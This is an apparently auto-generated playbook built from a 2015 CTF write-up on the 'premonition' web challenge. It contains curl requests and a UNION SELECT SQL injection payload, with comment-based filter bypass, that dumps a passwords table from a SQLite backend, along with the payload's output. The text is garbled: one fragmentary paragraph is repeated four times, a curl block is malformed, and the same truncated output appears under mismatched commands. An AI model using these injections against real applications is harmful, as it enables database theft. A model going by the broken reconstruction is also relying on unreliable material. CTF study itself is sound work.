# 9447 CTF 2015: premonition

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D37420961E48606F`
> Repository: ctfs/write-ups-2015
> Original path: 9447-ctf-2015/web/premonition/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/9447-ctf-2015/web/premonition/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 9447 CTF 2015
**Difficulty:** 

## Description

by f0rki We got an angular.js app that fetches data via a REST API. We identified the following valid URLs. We sent the following request, which returns us no results Next we tried the ineq parameter: operator is just inserted into the raw statement. The score parameter on the other hand seems to be bound using ?, like in prepared statements. restriction using C-style comments: To make things easier I created a small python function for doing the injections: part of the query. First thing we managed to dump the schema of the sqlite database: So the flag is probably in the s3ekr17_passwords table. We can just get the contents using a union select. Turns out each of the passwords of the users

## Concept

by f0rki We got an angular.js app that fetches data via a REST API. We identified the following valid URLs. We sent the following request, which returns us no results Next we tried the ineq parameter: operator is just inserted into the raw statement. The score parameter on the other hand seems to be bound using ?, like in prepared statements. restriction using C-style comments: To make things easier I created a small python function for doing the injections: part of the query. First thing we managed to dump the schema of the sqlite database: So the flag is probably in the s3ekr17_passwords table. We can just get the contents using a union select. Turns out each of the passwords of the users

## Objective

Reproduce the documented solution for 9447 CTF 2015: premonition and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

curl, python

## Phases

### analysis: Write-up

by f0rki We got an angular.js app that fetches data via a REST API. We identified the following valid URLs. We sent the following request, which returns us no results Next we tried the ineq parameter: operator is just inserted into the raw statement. The score parameter on the other hand seems to be bound using ?, like in prepared statements. restriction using C-style comments: To make things easier I created a small python function for doing the injections: part of the query. First thing we man

```bash
curl "http://premonition-p8l05mpz.9447.plumbing:9447/
    /firstname" -d "firstname=X"
    /lastname" -d "lastname=X"
    /class" -d "class=X"
    /score" -d "score=0&ineq=>"
    /date_birth" -d "date_birth=0&ineq=>"
```

**Expected:** Injecting: '>?/**/union/**/select/**/password,/**/password,/**/userid,/**/password/**/from/**/s3ekr17_passwords/**/order/**/by/**/userid--x'
[["9", "9", 0.0, "9"], ["4", "4", 1.0, "4"], ["4", "4", 2.0, "4"], ["7", "7", 3.0, "7"], ["{", "{", 4.0, "{"], ["u", "u", 5.0, "u"], ["S", "S", 6.0, "S"], ["e", "e", 7.0, "e"], ["r", "r", 8.0, "r"], ["A", "A", 9.0, "A"], ["g", "g", 10.0, "g"], ["e", "e", 11.0, "e"], ["n", "n", 12.0, "n"], ["T", "T", 13.0, "T"], ["s", "s", 14.0, "s"], ["_", "_", 15.0, "_"], ["a", "a", 16.0, "a"], ["N", "N", 17.0, "N"], ["d", "d", 18.0, "d"], ["_", "_", 19.0, "_"], ["s", "s", 20.0, "s"], ["p", "p", 21.0, "p"], ["a", "a", 22.0, "a"], ["C", "C", 23.0, "C"], ["e", "e", 24.0, "e"], ["s", "s", 25.0, "s"], ["_", "_", 26.0, "_"], ["a", "a", 27.0, "a"], ["R", "R", 28.0, "R"], ["e", "e", 29.0, "e"], ["_", "_", 30.0, "_"], ["p", "p", 31.0, "p"], ["e", "e", 32.0, "e"], ["a", "a", 33.0, "a"], ["s", "s", 34.0, "s"], ["A", "A", 35.0, "A"], ["n", "n", 36.0, "n"], ["t", "t", 37.0,

### analysis: Write-up (command 2)

by f0rki We got an angular.js app that fetches data via a REST API. We identified the following valid URLs. We sent the following request, which returns us no results Next we tried the ineq parameter: operator is just inserted into the raw statement. The score parameter on the other hand seems to be bound using ?, like in prepared statements. restriction using C-style comments: To make things easier I created a small python function for doing the injections: part of the query. First thing we man

Documented artifact:
url="http://premonition-p8l05mpz.9447.plumbing:9447/score"

**Expected:** Injecting: '>?/**/union/**/select/**/password,/**/password,/**/userid,/**/password/**/from/**/s3ekr17_passwords/**/order/**/by/**/userid--x'
[["9", "9", 0.0, "9"], ["4", "4", 1.0, "4"], ["4", "4", 2.0, "4"], ["7", "7", 3.0, "7"], ["{", "{", 4.0, "{"], ["u", "u", 5.0, "u"], ["S", "S", 6.0, "S"], ["e", "e", 7.0, "e"], ["r", "r", 8.0, "r"], ["A", "A", 9.0, "A"], ["g", "g", 10.0, "g"], ["e", "e", 11.0, "e"], ["n", "n", 12.0, "n"], ["T", "T", 13.0, "T"], ["s", "s", 14.0, "s"], ["_", "_", 15.0, "_"], ["a", "a", 16.0, "a"], ["N", "N", 17.0, "N"], ["d", "d", 18.0, "d"], ["_", "_", 19.0, "_"], ["s", "s", 20.0, "s"], ["p", "p", 21.0, "p"], ["a", "a", 22.0, "a"], ["C", "C", 23.0, "C"], ["e", "e", 24.0, "e"], ["s", "s", 25.0, "s"], ["_", "_", 26.0, "_"], ["a", "a", 27.0, "a"], ["R", "R", 28.0, "R"], ["e", "e", 29.0, "e"], ["_", "_", 30.0, "_"], ["p", "p", 31.0, "p"], ["e", "e", 32.0, "e"], ["a", "a", 33.0, "a"], ["s", "s", 34.0, "s"], ["A", "A", 35.0, "A"], ["n", "n", 36.0, "n"], ["t", "t", 37.0,

### analysis: Write-up (command 3)

by f0rki We got an angular.js app that fetches data via a REST API. We identified the following valid URLs. We sent the following request, which returns us no results Next we tried the ineq parameter: operator is just inserted into the raw statement. The score parameter on the other hand seems to be bound using ?, like in prepared statements. restriction using C-style comments: To make things easier I created a small python function for doing the injections: part of the query. First thing we man

```bash
curl "$url" -d "score=0&ineq=<"
[]
```

**Expected:** Injecting: '>?/**/union/**/select/**/password,/**/password,/**/userid,/**/password/**/from/**/s3ekr17_passwords/**/order/**/by/**/userid--x'
[["9", "9", 0.0, "9"], ["4", "4", 1.0, "4"], ["4", "4", 2.0, "4"], ["7", "7", 3.0, "7"], ["{", "{", 4.0, "{"], ["u", "u", 5.0, "u"], ["S", "S", 6.0, "S"], ["e", "e", 7.0, "e"], ["r", "r", 8.0, "r"], ["A", "A", 9.0, "A"], ["g", "g", 10.0, "g"], ["e", "e", 11.0, "e"], ["n", "n", 12.0, "n"], ["T", "T", 13.0, "T"], ["s", "s", 14.0, "s"], ["_", "_", 15.0, "_"], ["a", "a", 16.0, "a"], ["N", "N", 17.0, "N"], ["d", "d", 18.0, "d"], ["_", "_", 19.0, "_"], ["s", "s", 20.0, "s"], ["p", "p", 21.0, "p"], ["a", "a", 22.0, "a"], ["C", "C", 23.0, "C"], ["e", "e", 24.0, "e"], ["s", "s", 25.0, "s"], ["_", "_", 26.0, "_"], ["a", "a", 27.0, "a"], ["R", "R", 28.0, "R"], ["e", "e", 29.0, "e"], ["_", "_", 30.0, "_"], ["p", "p", 31.0, "p"], ["e", "e", 32.0, "e"], ["a", "a", 33.0, "a"], ["s", "s", 34.0, "s"], ["A", "A", 35.0, "A"], ["n", "n", 36.0, "n"], ["t", "t", 37.0,

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `9447-ctf-2015/web/premonition/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/9447-ctf-2015/web/premonition/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
